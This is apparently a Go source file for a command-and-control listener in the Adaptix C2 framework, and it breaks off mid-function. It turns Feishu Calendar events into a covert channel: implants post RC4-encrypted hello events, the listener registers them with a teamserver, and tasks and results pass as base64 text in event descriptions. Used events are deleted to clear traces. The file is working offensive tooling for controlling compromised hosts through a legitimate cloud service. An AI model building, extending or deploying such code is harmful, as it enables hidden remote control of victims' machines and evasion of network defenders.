package main

import (
	"context"
	"crypto/rand"
	"crypto/rc4"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"errors"
	"fmt"
	"strings"
	"sync"
	"time"
)

// ==================== Logging Helpers ====================

const enableFSCalLog = true

func logInfo(format string, args ...interface{}) {
	if !enableFSCalLog {
		return
	}
	timestamp := time.Now().Format("2006-01-02 15:04:05.000")
	msg := fmt.Sprintf(format, args...)
	fmt.Printf("[%s] [FSCal] [INFO] %s\n", timestamp, msg)
}

func logDebug(format string, args ...interface{}) {
	if !enableFSCalLog {
		return
	}
	timestamp := time.Now().Format("2006-01-02 15:04:05.000")
	msg := fmt.Sprintf(format, args...)
	fmt.Printf("[%s] [FSCal] [DEBUG] %s\n", timestamp, msg)
}

func logError(format string, args ...interface{}) {
	if !enableFSCalLog {
		return
	}
	timestamp := time.Now().Format("2006-01-02 15:04:05.000")
	msg := fmt.Sprintf(format, args...)
	fmt.Printf("[%s] [FSCal] [ERROR] %s\n", timestamp, msg)
}

func logWarn(format string, args ...interface{}) {
	if !enableFSCalLog {
		return
	}
	timestamp := time.Now().Format("2006-01-02 15:04:05.000")
	msg := fmt.Sprintf(format, args...)
	fmt.Printf("[%s] [FSCal] [WARN] %s\n", timestamp, msg)
}

// ==================== Config ====================

// TransportConfig holds the configuration for Feishu Calendar transport.
// Only operator_supplied_fields are present.  Runtime-derived fields
// (access token, calendar_id) are resolved at Start time.
type TransportConfig struct {
	Protocol string `json:"protocol"`

	AppId     string `json:"app_id"`
	AppSecret string `json:"app_secret"`

	PollInterval   int    `json:"poll_interval_sec"`
	MaxEventLength int    `json:"max_event_length"`
	RecvTimeout    int    `json:"recv_timeout_sec"`
	EncryptKey     string `json:"encrypt_key"`
}

// ResolvedTransportState holds values derived at runtime from the root credentials.
type ResolvedTransportState struct {
	AccessToken string
	CalendarID  string
}

// ConnectionState tracks the state of a single agent connection.
type ConnectionState struct {
	AgentID   string
	AgentType string

	ClientHelloID   string
	ClientChannelID string
	ServerHelloID   string
	ServerChannelID string

	ReadIndex   int
	ReadMsgIDs  map[string]bool // dedup processed message IDs (by event_id)
	CreatedAt   time.Time
	LastTickAt  time.Time

	cancel context.CancelFunc
}

// TransportFSCal implements the Feishu Calendar transport.
type TransportFSCal struct {
	Name   string
	Config TransportConfig
	Resolved ResolvedTransportState
	Client *FSCalClient
	Active bool

	connections   map[string]*ConnectionState
	knownAgentIDs map[string]bool
	removedAgents map[string]bool
	recvChunks    map[string]*chunkAssembly
	startedAt     time.Time
	mu            sync.RWMutex

	ctx      context.Context
	cancel   context.CancelFunc
	stopChan chan struct{}
	wg       sync.WaitGroup
}

type chunkAssembly struct {
	Total      int
	Parts      [][]byte
	Seen       []bool
	Count      int
	EventIDs   []string
	CreatedAt  time.Time
}

// Listener wraps the transport.
type Listener struct {
	transport *TransportFSCal
}

const (
	defaultPollInterval    = 3
	defaultMaxEventLength  = 40000
	defaultRecvTimeout     = 180
	minProcessPollInterval = 3
	maxQuotaBackoff        = 60
	messageDelimiter       = "##"
	removedAgentPrefix     = "removed_agent_"
	chunkAssemblyTimeout   = 300 // seconds
	maxChainDepth          = 20
	maxAccumulatedSize     = 1024 * 1024 // 1 MB
)

// generateConnectionID is no longer used — per the Calendar/Event model we use
// agent_id as the logical identity.  Kept for utility only.
func generateConnectionID() string {
	b := make([]byte, 16)
	rand.Read(b)
	return hex.EncodeToString(b)
}

func getDelimCount(s string) int {
	return strings.Count(s, messageDelimiter)
}

func retrieve(desc string, index int) string {
	parts := strings.Split(desc, messageDelimiter)
	if index < 0 || index >= len(parts) {
		return ""
	}
	return strings.TrimSpace(parts[index])
}

func isAgentEvent(summary string, agentID string) bool {
	// Matches hello_{agentID}, client_channel_{agentID}, server_{agentID}, server_channel_{agentID}
	return strings.HasPrefix(summary, "hello_"+agentID) ||
		strings.HasPrefix(summary, "client_channel_"+agentID) ||
		strings.HasPrefix(summary, "server_"+agentID) ||
		strings.HasPrefix(summary, "server_channel_"+agentID)
}

func removedAgentDataScope(listenerName string) string {
	return "beacon_listener_feishu_cal:" + listenerName
}

func processPollIntervalSeconds(configured int) int {
	if configured < minProcessPollInterval {
		return minProcessPollInterval
	}
	return configured
}

func isQuotaError(err error) bool {
	if err == nil {
		return false
	}
	msg := strings.ToLower(err.Error())
	return strings.Contains(msg, "rate limit") ||
		strings.Contains(msg, "rate_limit") ||
		strings.Contains(msg, "too many requests") ||
		strings.Contains(msg, "error 429") ||
		strings.Contains(msg, "190004") ||
		strings.Contains(msg, "190005") ||
		strings.Contains(msg, "190010")
}

func quotaBackoffSeconds(count int, base int) int {
	if base < minProcessPollInterval {
		base = minProcessPollInterval
	}
	if count < 1 {
		count = 1
	}
	backoff := base
	for i := 1; i < count; i++ {
		backoff *= 2
		if backoff >= maxQuotaBackoff {
			return maxQuotaBackoff
		}
	}
	return backoff
}

func minInt(a, b int) int {
	if a < b {
		return a
	}
	return b
}

// ==================== Start ====================

func (t *TransportFSCal) Start(ts Teamserver) error {
	logInfo("========== Starting listener '%s' ==========", t.Name)
	logInfo("Listener config: AppId=%s..., PollInterval=%ds, MaxEventLength=%d, RecvTimeout=%ds",
		t.Config.AppId[:minInt(8, len(t.Config.AppId))], t.Config.PollInterval, t.Config.MaxEventLength, t.Config.RecvTimeout)

	t.ctx, t.cancel = context.WithCancel(context.Background())
	t.Client = NewFSCalClient(t.Config.AppId, t.Config.AppSecret)

	// Resolve access token
	token, err := t.Client.RequestAccessToken()
	if err != nil {
		logError("Failed to obtain access token: %v", err)
		return fmt.Errorf("failed to obtain access token: %w", err)
	}
	t.Resolved.AccessToken = token
	logInfo("Access token obtained (len=%d)", len(token))

	// Resolve calendar: search then create if not found
	calendarID, err := t.resolveCalendar()
	if err != nil {
		logError("Failed to resolve calendar: %v", err)
		return fmt.Errorf("failed to resolve calendar: %w", err)
	}
	t.Resolved.CalendarID = calendarID
	logInfo("Calendar resolved: %s", calendarID)

	// Verify access
	if err := t.Client.VerifyCalendar(calendarID); err != nil {
		logError("Failed to verify calendar access: %v", err)
		return fmt.Errorf("failed to verify calendar access: %w", err)
	}
	logInfo("Calendar '%s' access verified", calendarID)

	t.startedAt = time.Now()
	t.Active = true
	t.loadRemovedAgents(ts)
	logInfo("Listener '%s' is now ACTIVE (startedAt=%s), starting listen loop", t.Name, t.startedAt.Format(time.RFC3339))

	t.wg.Add(1)
	go t.listenLoop(ts)

	logInfo("Listener '%s' start complete", t.Name)
	return nil
}

func (t *TransportFSCal) resolveCalendar() (string, error) {
	logDebug("Resolving calendar by search for 'adaptix_cc_v1'...")
	calendars, err := t.Client.SearchCalendars("adaptix_cc_v1")
	if err != nil {
		return "", fmt.Errorf("calendar search failed: %w", err)
	}

	// Filter to role=owner, pick smallest calendar_id
	var bestCalID string
	for _, cal := range calendars {
		if cal.Role != "owner" {
			continue
		}
		if bestCalID == "" || cal.CalendarID < bestCalID {
			bestCalID = cal.CalendarID
		}
	}
	if bestCalID != "" {
		logInfo("resolveCalendar: found existing calendar %s (role=owner)", bestCalID)
		return bestCalID, nil
	}

	// No owner calendar found — create one
	logInfo("resolveCalendar: no existing owner calendar, creating new one...")
	cal, err := t.Client.CreateCalendar("adaptix_cc_v1", "Adaptix C2 protocol channel — do not modify", "private")
	if err != nil {
		return "", fmt.Errorf("calendar create failed: %w", err)
	}
	logInfo("resolveCalendar: created calendar %s", cal.CalendarID)
	return cal.CalendarID, nil
}

// ==================== Listen Loop ====================

func (t *TransportFSCal) listenLoop(ts Teamserver) {
	defer t.wg.Done()
	defer logInfo("Listen loop exited")

	pollSeconds := processPollIntervalSeconds(t.Config.PollInterval)
	logInfo("Listen loop started (poll interval: %ds)", pollSeconds)
	ticker := time.NewTicker(time.Duration(pollSeconds) * time.Second)
	defer ticker.Stop()

	loopCount := 0
	quotaBackoffCount := 0

	for {
		select {
		case <-t.ctx.Done():
			logInfo("Listen loop: context cancelled, exiting")
			return
		case <-t.stopChan:
			logInfo("Listen loop: stop signal received, exiting")
			return
		case <-ticker.C:
			loopCount++
			logDebug("Poll cycle #%d: checking for new agents...", loopCount)

			helloEvent, agentID, err := t.checkNewAgent()
			if err != nil {
				if isQuotaError(err) {
					quotaBackoffCount++
					backoff := quotaBackoffSeconds(quotaBackoffCount, pollSeconds)
					logWarn("Poll cycle #%d: API quota/rate limit hit (backoff=%ds): %v", loopCount, backoff, err)
					select {
					case <-t.ctx.Done():
						return
					case <-t.stopChan:
						return
					case <-time.After(time.Duration(backoff) * time.Second):
					}
					continue
				}
				quotaBackoffCount = 0
				logError("Poll cycle #%d: error checking new agent: %v", loopCount, err)
				continue
			}
			quotaBackoffCount = 0

			if helloEvent == nil {
				logDebug("Poll cycle #%d: no new agents found", loopCount)
				continue
			}

			logInfo("Poll cycle #%d: new hello detected! agentID=%s, eventID=%s",
				loopCount, agentID, helloEvent.EventID)

			t.wg.Add(1)
			go func(ev *FSEventData, aid string) {
				defer t.wg.Done()
				if err := t.handleNewConnection(ts, ev, aid); err != nil {
					logError("Failed to handle new connection agentID=%s: %v", aid, err)
				}
			}(helloEvent, agentID)
		}
	}
}

func (t *TransportFSCal) checkNewAgent() (*FSEventData, string, error) {
	t.mu.Lock()
	defer t.mu.Unlock()

	// Use anchor_time + page_token to paginate through all events.
	// The Feishu list API returns events sorted by start_time ascending.
	anchorTime := fmt.Sprintf("%d", t.startedAt.Unix()-60) // 60s before start
	pageToken := ""
	pageCount := 0

	for {
		pageCount++
		logDebug("checkNewAgent: fetching page %d (anchor=%s, token=%q)...", pageCount, anchorTime, pageToken)
		events, nextToken, hasMore, err := t.Client.ListEvents(t.Resolved.CalendarID, anchorTime, pageToken, "", "")
		if err != nil {
			return nil, "", fmt.Errorf("list events failed: %w", err)
		}
		logDebug("checkNewAgent: page %d returned %d events", pageCount, len(events))

		for _, ev := range events {
			if ev == nil || ev.Status == "cancelled" {
				continue
			}
			summary := ev.Summary
			if !strings.HasPrefix(summary, "hello_") {
				continue
			}
			// hello_ prefix is 6 chars, agent ID is exactly 8 hex chars
			agentID := summary[6:]
			if len(agentID) != 8 {
				continue
			}
			// Validate agentID is hex
			if _, err := hex.DecodeString(agentID); err != nil {
				continue
			}

			if t.knownAgentIDs[agentID] {
				continue
			}
			t.knownAgentIDs[agentID] = true
			logInfo("checkNewAgent: NEW agent detected! agentID=%s, eventID=%s", agentID, ev.EventID)
			return ev, agentID, nil
		}

		if !hasMore || nextToken == "" {
			break
		}
		pageToken = nextToken
	}

	return nil, "", nil
}

// ==================== Handshake ====================

func (t *TransportFSCal) handleNewConnection(ts Teamserver, helloEvent *FSEventData, agentID string) error {
	logInfo("========== Handling new connection: agentID=%s ==========", agentID)
	logDebug("handleNewConnection: helloEvent ID=%s, location=%s, desc.len=%d",
		helloEvent.EventID, helloEvent.LocationName, len(helloEvent.Description))

	// Parse beat from hello description
	beatData, err := base64.StdEncoding.DecodeString(helloEvent.Description)
	if err != nil || len(beatData) < 8 {
		logError("handleNewConnection: agentID=%s - invalid beat data (err=%v, decodedLen=%d)", agentID, err, len(beatData))
		return fmt.Errorf("invalid beat data in hello event")
	}

	// RC4 decrypt beat
	encKey, err := hex.DecodeString(t.Config.EncryptKey)
	if err != nil {
		return fmt.Errorf("invalid encrypt key: %w", err)
	}
	rc4crypt, err := rc4.NewCipher(encKey)
	if err != nil {
		return fmt.Errorf("failed to create RC4 cipher: %w", err)
	}
	decryptedBeat := make([]byte, len(beatData))
	rc4crypt.XORKeyStream(decryptedBeat, beatData)

	beatAgentType := binary.BigEndian.Uint32(decryptedBeat[0:4])
	beatAgentID := binary.BigEndian.Uint32(decryptedBeat[4:8])
	agentTypeStr := fmt.Sprintf("%08x", beatAgentType)
	beatAgentIDStr := fmt.Sprintf("%08x", beatAgentID)

	// Verify agentID from metadata matches decrypted beat
	if beatAgentIDStr != agentID {
		logError("handleNewConnection: agentID mismatch — metadata=%s, decrypted beat=%s", agentID, beatAgentIDStr)
		t.cleanupAgentEvents(agentID, helloEvent.EventID)
		return fmt.Errorf("agent ID mismatch")
	}
	logInfo("handleNewConnection: agentID=%s - parsed agent: type=%s, extraBeat=%d bytes", agentID, agentTypeStr, len(decryptedBeat)-8)

	// Check removed-agent tombstone
	if t.isRemovedAgent(agentID) {
		logWarn("handleNewConnection: agentID=%s - agent was removed previously; deleting events instead of re-registering", agentID)
		t.cleanupAgentEvents(agentID, "")
		return nil
	}

	// Get client channel ID from hello location
	clientChannelID := helloEvent.LocationName
	if clientChannelID == "" {
		logError("handleNewConnection: agentID=%s - hello event has no location", agentID)
		return fmt.Errorf("hello event has no location (client_channel_id)")
	}

	// Verify client channel exists
	clientEv, err := t.Client.GetEvent(t.Resolved.CalendarID, clientChannelID)
	if err != nil || clientEv.Status == "cancelled" {
		logError("handleNewConnection: agentID=%s - client_channel verification failed (err=%v)", agentID, err)
		return fmt.Errorf("client_channel does not exist or is cancelled")
	}

	// Search for existing server-side events (for restart recovery)
	var serverChannelID string
	var serverHelloID string
	existingReadIndex := 0

	serverChannelSummary := "server_channel_" + agentID
	serverHelloSummary := "server_" + agentID

	allEvs, err := t.Client.ListAllEvents(t.Resolved.CalendarID, "")
	if err == nil {
		for _, ev := range allEvs {
			if ev.Status == "cancelled" {
				continue
			}
			if ev.Summary == serverChannelSummary {
				serverChannelID = ev.EventID
			}
			if ev.Summary == serverHelloSummary {
				serverHelloID = ev.EventID
			}
		}
	}

	// Check for stale orphan
	if !ts.TsAgentIsExists(agentID) && (serverChannelID != "" || serverHelloID != "" || getDelimCount(clientEv.Description) > 0) {
		logWarn("handleNewConnection: agentID=%s - stale orphan detected; marking removed", agentID)
		t.markRemovedAgent(ts, agentID)
		t.cleanupAgentEvents(agentID, "")
		return nil
	}

	// Create server channel if not reusing
	if serverChannelID == "" {
		logDebug("handleNewConnection: agentID=%s - creating new server_channel...", agentID)
		sev, err := t.Client.CreateEvent(t.Resolved.CalendarID, serverChannelSummary, "", "", "", false)
		if err != nil {
			return fmt.Errorf("failed to create server_channel: %w", err)
		}
		serverChannelID = sev.EventID
		logDebug("handleNewConnection: agentID=%s - server_channel created: %s", agentID, serverChannelID)
	} else {
		existingReadIndex = getDelimCount(clientEv.Description)
		logInfo("handleNewConnection: agentID=%s - reusing existing server_channel=%s, skipping %d messages", agentID, serverChannelID, existingReadIndex)
	}

	// Fast handshake: update hello.location with server_channel_id
	logDebug("handleNewConnection: agentID=%s - updating hello.location with server_channel_id", agentID)
	if err := t.Client.PatchEvent(t.Resolved.CalendarID, helloEvent.EventID, "", serverChannelID, false); err != nil {
		logWarn("handleNewConnection: agentID=%s - failed to update hello.location: %v", agentID, err)
	}

	// Create server hello if not reusing
	if serverHelloID == "" {
		logDebug("handleNewConnection: agentID=%s - creating server hello...", agentID)
		shev, err := t.Client.CreateEvent(t.Resolved.CalendarID, serverHelloSummary, "", "", serverChannelID, false)
		if err != nil {
			if serverChannelID != "" {
				t.Client.DeleteEvent(t.Resolved.CalendarID, serverChannelID)
			}
			return fmt.Errorf("failed to create server hello: %w", err)
		}
		serverHelloID = shev.EventID
		logDebug("handleNewConnection: agentID=%s - server_hello created: %s", agentID, serverHelloID)
	}

	// Create connection state
	connCtx, connCancel := context.WithCancel(t.ctx)
	conn := &ConnectionState{
		AgentID:         agentID,
		AgentType:       agentTypeStr,
		ClientHelloID:   helloEvent.EventID,
		ClientChannelID: clientChannelID,
		ServerHelloID:   serverHelloID,
		ServerChannelID: serverChannelID,
		ReadIndex:       existingReadIndex,
		ReadMsgIDs:      make(map[string]bool),
		CreatedAt:       time.Now(),
		LastTickAt:      time.Now(),
		cancel:          connCancel,
	}

	t.mu.Lock()
	t.connections[agentID] = conn
	connCount := len(t.connections)
	t.mu.Unlock()
	logDebug("handleNewConnection: agentID=%s - connection state stored (total: %d)", agentID, connCount)

	// Register agent with Teamserver
	if !ts.TsAgentIsExists(agentID) {
		logInfo("handleNewConnection: agentID=%s - registering NEW agent with teamserver...", agentID)
		_, err = ts.TsAgentCreate(agentTypeStr, agentID, decryptedBeat[8:], t.Name, "feishu_cal", true)
		if err != nil {
			logError("handleNewConnection: agentID=%s - failed to create agent: %v", agentID, err)
			t.closeConnection(conn)
			return fmt.Errorf("failed to create agent: %w", err)
		}
		logInfo("handleNewConnection: agentID=%s - agent registered successfully", agentID)
	} else {
		logInfo("handleNewConnection: agentID=%s - agent already exists, reusing", agentID)
	}

	logInfo("handleNewConnection: agentID=%s - connection established! Starting process loop", agentID)

	t.wg.Add(1)
	go t.processConnection(ts, conn, connCtx)

	return nil
}

// ==================== Process Loop ====================

func (t *TransportFSCal) processConnection(ts Teamserver, conn *ConnectionState, ctx context.Context) {
	defer t.wg.Done()
	defer logInfo("processConnection: agentID=%s - process loop exited", conn.AgentID)

	pollSeconds := processPollIntervalSeconds(t.Config.PollInterval)
	logInfo("processConnection: agentID=%s - process loop started (tick=%ds, timeout=%ds)", conn.AgentID, pollSeconds, t.Config.RecvTimeout)

	ticker := time.NewTicker(time.Duration(pollSeconds) * time.Second)
	defer ticker.Stop()

	timeoutCount := 0
	quotaBackoffCount := 0
	maxTimeouts := t.Config.RecvTimeout
	cycleCount := 0

	for {
		select {
		case <-ctx.Done():
			logInfo("processConnection: agentID=%s - context cancelled, exiting", conn.AgentID)
			return
		case <-ticker.C:
			cycleCount++

			recvData, received, err := t.iRecv(conn)
			if err != nil {
				if errors.Is(err, context.Canceled) {
					return
				}
				if isQuotaError(err) {
					quotaBackoffCount++
					backoff := quotaBackoffSeconds(quotaBackoffCount, pollSeconds)
					logWarn("processConnection: agentID=%s - API quota hit (backoff=%ds): %v", conn.AgentID, backoff, err)
					select {
					case <-ctx.Done():
						return
					case <-time.After(time.Duration(backoff) * time.Second):
					}
					continue
				}
				quotaBackoffCount = 0
				logError("processConnection: agentID=%s - recv error (cycle #%d, timeout #%d/%d): %v",
					conn.AgentID, cycleCount, timeoutCount+1, maxTimeouts, err)
				timeoutCount++
				if timeoutCount >= maxTimeouts {
					logWarn("processConnection: agentID=%s - CONNECTION TIMED OUT", conn.AgentID)
					t.closeConnection(conn)
					return
				}
				continue
			}
			quotaBackoffCount = 0

			if received {
				timeoutCount = 0
				conn.LastTickAt = time.Now()
				if err := ts.TsAgentSetTick(conn.AgentID, t.Name); err != nil {
					logWarn("processConnection: agentID=%s - tick failed, closing orphan: %v", conn.AgentID, err)
					t.markRemovedAgent(ts, conn.AgentID)
					t.closeConnection(conn)
					return
				}

				if len(recvData) > 0 {
					logDebug("processConnection: agentID=%s - received %d bytes, processing...", conn.AgentID, len(recvData))
					if err := ts.TsAgentProcessData(conn.AgentID, recvData); err != nil {
						logWarn("processConnection: agentID=%s - data processing failed, closing orphan: %v", conn.AgentID, err)
						t.markRemovedAgent(ts, conn.AgentID)
						t.closeConnection(conn)
						return
					}
				} else {
					logDebug("processConnection: agentID=%s - empty heartbeat received", conn.AgentID)
				}
			}

			// Get pending tasks
			sendData, err := ts.TsAgentGetHostedAll(conn.AgentID, 100*1024*1024)
			if err != nil {
				logWarn("processConnection: agentID=%s - failed to get hosted tasks, closing orphan: %v", conn.AgentID, err)
				t.markRemovedAgent(ts, conn.AgentID)
				t.closeConnection(conn)
				return
			}

			if len(sendData) > 0 {
				logDebug("processConnection: agentID=%s - sending %d bytes to agent", conn.AgentID, len(sendData))
				if err := t.iSend(conn, sendData); err != nil {
					logError("processConnection: agentID=%s - send error: %v", conn.AgentID, err)
				}
			}

			if cycleCount%30 == 0 {
				logDebug("processConnection: agentID=%s - status: alive, cycles=%d, timeouts=%d/%d",
					conn.AgentID, cycleCount, timeoutCount, maxTimeouts)
			}
		}
	}
}

// ==================== iSend / iRecv ====================

func (t *TransportFSCal) iSend(conn *ConnectionState, data []byte) error {
	logDebug("iSend: agentID=%s - sending %d bytes via server_channel=%s", conn.AgentID, len(data), conn.ServerChannelID)

	encoded := base64.StdEncoding.EncodeToString(data)
	fullMsg := encoded + messageDelimiter

	// If a single message exceeds the event limit, split across chained events
	if len(fullMsg) >= t.Config.MaxEventLength {
		logInfo("iSend: agentID=%s - oversized message (%d chars), chunking...", conn.AgentID, len(fullMsg))
		return t.iSendChunked(conn, encoded)
	}

	// Get current server_channel
	event, err := t.Client.GetEvent(t.Resolved.CalendarID, conn.ServerChannelID)
	if err != nil {
		return fmt.Errorf("failed to get server_channel: %w", err)
	}
	if event.Status == "cancelled" {
		return fmt.Errorf("server_channel is cancelled")
	}

	currentLen := len(event.Description)
	newTotalLen := currentLen + len(fullMsg)

	if newTotalLen >= t.Config.MaxEventLength {
		logInfo("iSend: agentID=%s - channel full, rotating...", conn.AgentID)
		// Create new channel
		summary := "server_channel_" + conn.AgentID
		newEvent, err := t.Client.CreateEvent(t.Resolved.CalendarID, summary, fullMsg, "", "", false)
		if err != nil {
			return fmt.Errorf("failed to create new server_channel: %w", err)
		}
		// Link old → new
		if err := t.Client.PatchEvent(t.Resolved.CalendarID, conn.ServerChannelID, "", newEvent.EventID, false); err != nil {
			return fmt.Errorf("failed to link old → new channel: %w", err)
		}
		conn.ServerChannelID = newEvent.EventID
		logInfo("iSend: agentID=%s - channel switched: %s", conn.AgentID, newEvent.EventID)
	} else {
		newDesc := event.Description + fullMsg
		if err := t.Client.PatchEvent(t.Resolved.CalendarID, conn.ServerChannelID, newDesc, "", false); err != nil {
			return fmt.Errorf("failed to update server_channel: %w", err)
		}
	}

	return nil
}

func (t *TransportFSCal) iSendChunked(conn *ConnectionState, encoded string) error {
	maxChunk := t.Config.MaxEventLength - 1
	if maxChunk < 4 {
		return fmt.Errorf("max_event_length too small for chunking (%d)", t.Config.MaxEventLength)
	}

	summary := "server_channel_" + conn.AgentID
	var prevEventID string
	var firstEventID string
	offset := 0

	for offset < len(encoded) {
		end := offset + maxChunk
		if end > len(encoded) {
			end = len(encoded)
		}
		chunk := encoded[offset:end]
		isLast := (end >= len(encoded))

		desc := chunk
		if isLast {
			desc += messageDelimiter
		}

		ev, err := t.Client.CreateEvent(t.Resolved.CalendarID, summary, desc, "", "", false)
		if err != nil {
			return fmt.Errorf("chunked send failed at offset %d: %w", offset, err)
		}

		if prevEventID != "" {
			t.Client.PatchEvent(t.Resolved.CalendarID, prevEventID, "", ev.EventID, false)
		}
		if firstEventID == "" {
			firstEventID = ev.EventID
		}
		prevEventID = ev.EventID
		offset = end

		// Small delay between chunks for rate limiting
		time.Sleep(200 * time.Millisecond)
	}

	// Link current channel to first chunk
	if conn.ServerChannelID != "" && firstEventID != "" {
		t.Client.PatchEvent(t.Resolved.CalendarID, conn.ServerChannelID, "", firstEventID, false)
	}

	conn.ServerChannelID = prevEventID
	logInfo("iSendChunked: agentID=%s - chunked send complete, active=%s", conn.AgentID, prevEventID)
	return nil
}

func (t *TransportFSCal) iRecv(conn *ConnectionState) ([]byte, bool, error) {
	event, err := t.Client.GetEvent(t.Resolved.CalendarID, conn.ClientChannelID)
	if err != nil {
		return nil, false, fmt.Errorf("failed to get client_channel: %w", err)
	}
	if event.Status == "cancelled" {
		return nil, false, fmt.Errorf("client_channel is cancelled")
	}

	msgCount := getDelimCount(event.Description)
	logDebug("iRecv: agentID=%s - msgCount=%d, readIndex=%d, location=%s", conn.AgentID, msgCount, conn.ReadIndex, event.LocationName)

	if msgCount > conn.ReadIndex {
		encoded := retrieve(event.Description, conn.ReadIndex)
		conn.ReadIndex++
		logDebug("iRecv: agentID=%s - message at index %d/%d (encoded len=%d)", conn.AgentID, conn.ReadIndex-1, msgCount, len(encoded))

		decoded, err := base64.StdEncoding.DecodeString(encoded)
		if err != nil {
			return nil, false, fmt.Errorf("failed to decode message: %w", err)
		}
		return decoded, true, nil
	}

	// Check for partial (chunked) message
	if len(event.Description) > 0 && msgCount == 0 && event.LocationName != "" {
		logInfo("iRecv: agentID=%s - partial chunk detected, accumulating...", conn.AgentID)
		decoded, err := t.iRecvAccumulate(conn, event.Description, event.LocationName)
		if err != nil {
			return nil, false, err
		}
		if decoded != nil {
			return decoded, true, nil
		}
		return nil, false, nil
	}

	// Normal chain follow: fully consumed, switch to next node
	if event.LocationName != "" {
		logInfo("iRecv: agentID=%s - switching to next client_channel: %s", conn.AgentID, event.LocationName)
		t.Client.DeleteEvent(t.Resolved.CalendarID, conn.ClientChannelID)
		conn.ClientChannelID = event.LocationName
		conn.ReadIndex = 0
		return t.iRecv(conn)
	}

	return nil, false, nil
}

func (t *TransportFSCal) iRecvAccumulate(conn *ConnectionState, initialDesc string, nextLocation string) ([]byte, error) {
	accumulated := initialDesc
	currentLocation := nextLocation
	var consumedChannels []string

	firstChannelID := conn.ClientChannelID

	for currentLocation != "" {
		consumedChannels = append(consumedChannels, currentLocation)

		event, err := t.Client.GetEvent(t.Resolved.CalendarID, currentLocation)
		if err != nil {
			return nil, fmt.Errorf("accumulate: failed to get channel %s: %w", currentLocation, err)
		}
		if event.Status == "cancelled" {
			return nil, fmt.Errorf("accumulate: channel %s is cancelled", currentLocation)
		}

		accumulated += event.Description
		delimIdx := strings.Index(accumulated, messageDelimiter)

		if delimIdx >= 0 {
			encoded := accumulated[:delimIdx]
			rest := accumulated[delimIdx+len(messageDelimiter):]

			logInfo("iRecvAccumulate: agentID=%s - reassembled %d chars across %d channels", conn.AgentID, len(encoded), len(consumedChannels)+1)

			// Write trailing data back to last channel
			if len(rest) > 0 {
				t.Client.PatchEvent(t.Resolved.CalendarID, currentLocation, rest, "", false)
			} else if event.LocationName != "" {
				t.Client.DeleteEvent(t.Resolved.CalendarID, currentLocation)
			}

			// Delete intermediate channels
			for _, chID := range consumedChannels {
				if chID != currentLocation || event.LocationName == "" {
					t.Client.DeleteEvent(t.Resolved.CalendarID, chID)
				}
			}

			// Delete first channel and switch
			t.Client.DeleteEvent(t.Resolved.CalendarID, firstChannelID)
			conn.ClientChannelID = currentLocation
			conn.ReadIndex = 0

			decoded, err := base64.StdEncoding.DecodeString(encoded)
			if err != nil {
				return nil, fmt.Errorf("accumulate: base64 decode failed: %w", err)
			}
			return decoded, nil
		}

		currentLocation = event.LocationName
	}

	// Exhausted chain without delimiter
	logWarn("iRecvAccumulate: agentID=%s - reached end of chain without delimiter", conn.AgentID)
	return nil, nil
}

// ==================== Cleanup ====================

func (t *TransportFSCal) closeConnection(conn *ConnectionState) {
	logInfo("closeConnection: agentID=%s - cleaning up...", conn.AgentID)

	if conn.cancel != nil {
		conn.cancel()
	}

	connID := conn.AgentID
	deleteIDs := make(map[string]string)

	events, err := t.Client.ListAllEvents(t.Resolved.CalendarID, "")
	if err == nil {
		for _, ev := range events {
			if ev == nil || ev.Status == "cancelled" {
				continue
			}
			if isAgentEvent(ev.Summary, connID) {
				deleteIDs[ev.EventID] = ev.Summary
			}
		}
	}

	logInfo("closeConnection: agentID=%s - found %d events to delete", connID, len(deleteIDs))
	deletedCount := 0
	for eventID, summary := range deleteIDs {
		if err := t.Client.DeleteEvent(t.Resolved.CalendarID, eventID); err != nil {
			logWarn("closeConnection: agentID=%s - failed to delete event %s (%s): %v", connID, eventID, summary, err)
		} else {
			deletedCount++
		}
	}

	t.mu.Lock()
	delete(t.connections, conn.AgentID)
	remaining := len(t.connections)
	t.mu.Unlock()

	logInfo("closeConnection: agentID=%s - connection closed (deleted %d events, remaining: %d, lifetime: %s)",
		conn.AgentID, deletedCount, remaining, time.Since(conn.CreatedAt).Round(time.Second))
}

func (t *TransportFSCal) cleanupAgentEvents(agentID string, extraEventID string) {
	deleteIDs := make(map[string]string)
	if extraEventID != "" {
		deleteIDs[extraEventID] = "extra"
	}

	events, err := t.Client.ListAllEvents(t.Resolved.CalendarID, "")
	if err == nil {
		for _, ev := range events {
			if ev == nil || ev.Status == "cancelled" {
				continue
			}
			if isAgentEvent(ev.Summary, agentID) {
				deleteIDs[ev.EventID] = ev.Summary
			}
		}
	}

	deletedCount := 0
	for eventID := range deleteIDs {
		if t.Client.DeleteEvent(t.Resolved.CalendarID, eventID) == nil {
			deletedCount++
		}
	}
	logInfo("cleanupAgentEvents: agentID=%s - deleted %d events", agentID, deletedCount)
}

func (t *TransportFSCal) cleanupAgent(agentID string) error {
	if agentID == "" {
		return fmt.Errorf("agent_id is required")
	}
	t.markRemovedAgent(Ts, agentID)

	t.mu.RLock()
	var targets []*ConnectionState
	for _, conn := range t.connections {
		if conn.AgentID == agentID {
			targets = append(targets, conn)
		}
	}
	t.mu.RUnlock()

	if len(targets) == 0 {
		logWarn("cleanupAgent: agentID=%s - no active connection found", agentID)
		return nil
	}

	for _, target := range targets {
		t.closeConnection(target)
	}
	return nil
}

func (t *TransportFSCal) loadRemovedAgents(ts Teamserver) {
	scope := removedAgentDataScope(t.Name)
	keys, err := ts.TsExtenderDataKeys(scope)
	if err != nil {
		logWarn("loadRemovedAgents: failed to load removed-agent keys: %v", err)
		return
	}

	t.mu.Lock()
	if t.removedAgents == nil {
		t.removedAgents = make(map[string]bool)
	}
	loaded := 0
	for _, key := range keys {
		if !strings.HasPrefix(key, removedAgentPrefix) {
			continue
		}
		agentID := strings.TrimPrefix(key, removedAgentPrefix)
		if agentID == "" {
			continue
		}
		t.removedAgents[agentID] = true
		loaded++
	}
	t.mu.Unlock()
	logInfo("loadRemovedAgents: loaded %d removed-agent tombstones", loaded)
}

func (t *TransportFSCal) markRemovedAgent(ts Teamserver, agentID string) {
	if agentID == "" {
		return
	}

	t.mu.Lock()
	if t.removedAgents == nil {
		t.removedAgents = make(map[string]bool)
	}
	alreadyMarked := t.removedAgents[agentID]
	t.removedAgents[agentID] = true
	t.mu.Unlock()

	if alreadyMarked {
		return
	}

	key := removedAgentPrefix + agentID
	if err := ts.TsExtenderDataSave(removedAgentDataScope(t.Name), key, []byte("1")); err != nil {
		logWarn("markRemovedAgent: failed to persist removed agent %s: %v", agentID, err)
		return
	}
